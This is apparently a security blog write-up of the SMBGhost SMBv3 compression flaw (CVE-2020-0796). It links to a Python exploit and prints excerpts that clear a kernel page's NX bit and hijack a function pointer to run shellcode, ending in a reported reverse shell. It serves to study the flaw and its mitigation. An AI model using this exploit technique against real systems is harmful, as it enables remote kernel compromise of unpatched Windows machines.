---
layout: post
title: "SMBGhost - CVE-2020-0796"
date: 2026-2-4
---

## 1. Introduction

This analysis details the vulnerability CVE-2020-0796, known as SMBGhost, which affects the SMBv3.1.1 protocol on Windows 10 and Server 2019 systems. The flaw allows for remote code execution (RCE) and local privilege escalation (LPE) due to an error in the handling of packet compression.

The **Server Message Block (SMB)** protocol operates at the application layer (port 445) for file and printer sharing. The vulnerability specifically resides in the compression extension introduced in version 3.1.

## 2. The Vulnerability (*Integer Overflow*)
The error occurs in the Srv2DecompressData function of the srv2.sys driver. The system does not properly validate the size of the decompressed data.
- An attacker sends a malicious packet with a manipulated OriginalCompressedSegmentSize value.
- This causes an integer overflow when allocating memory.

The result is a buffer overflow that allows overwriting adjacent memory in the kernel.

![SMBGhost](/img/SMBGhost_1.png)

## 3. Exploit Analysis

The developed script demonstrates how to exploit this flaw to achieve code execution. The process is divided into arbitrary read/write and mitigation bypass.

**[Click here to download the exploit code (Python)](/archivos_posts/Exploit_SMBGhost.py)**

In the following figure, we can see the test environment setup:

![SMBGhost](/img/SMBGhost_2.png)

### Phase 1: PTE (Page Table Entries) Manipulation

To execute code on modern systems, we must evade DEP/NX (No-Execute) protection. The exploit locates the page table entry (PTE) corresponding to the memory where our shellcode resides and modifies the permission bits.

**Key code snippet (Clearing the NX bit):**
In the SMBleedingGhost.py script, the address of the PTE is calculated and the byte controlling the execution bit is modified:

```
shellcode_pte = get_pt_from_va(shellcode_address, pte_base)
modify_address = shellcode_pte + 7

# Reading the current bits
pte_bits = leer(ip_victima, dir_srvnet, dir_pool_memoria, 1, modify_address)

# Modification: An AND mask with 0x7F is applied to clear the NX bit (Bit 63)
# This marks the memory page as "Executable"
pte_bits = bytes([pte_bits[0] & 0x7F])  # clear NX bit

# Writing the modified bits to kernel memory
escribir(ip_victima, pte_bits, modify_address)
print('NX bit cleared!')
```

### Phase 2: Shellcode Execution

Once the memory is executable, the exploit overwrites a system function pointer to redirect the execution flow to the shellcode.

```
# Preparing the pointer to the shellcode
callback_ptr = struct.pack('<Q', shellcode_address)
# Target address to overwrite (Function Pointer Hijacking)
callback_ptr_address = dir_pool_memoria + 0x50 + 0x1600

# Writing the pointer and triggering execution
escribir(ip_victima, callback_ptr, callback_ptr_address)
llamar_funcion(ip_victima, callback_ptr_address, nt_base_ptr)
```

In the following figure, we can see the *reverse shell* that opens in the terminal and a message indicating that the process has completed successfully.

![SMBGhost](/img/SMBGhost_3.png)

## 4. Conclusion
SMBGhost demonstrates how a simple arithmetic flaw in a new feature (compression) can completely compromise kernel security. The main mitigation consists of disabling SMBv3 compression or applying Microsoft's security patches from March 2020.

**[To view the complete technical report, you can download it by clicking here (PDF)](/archivos_posts/Informe_SMBGhost.pdf)**

---
**Written by Daniel Barbeyto Torres, Manuel Noya Vázquez, and Iker Jesus Pérez García**, *supported by language model tools for writing.*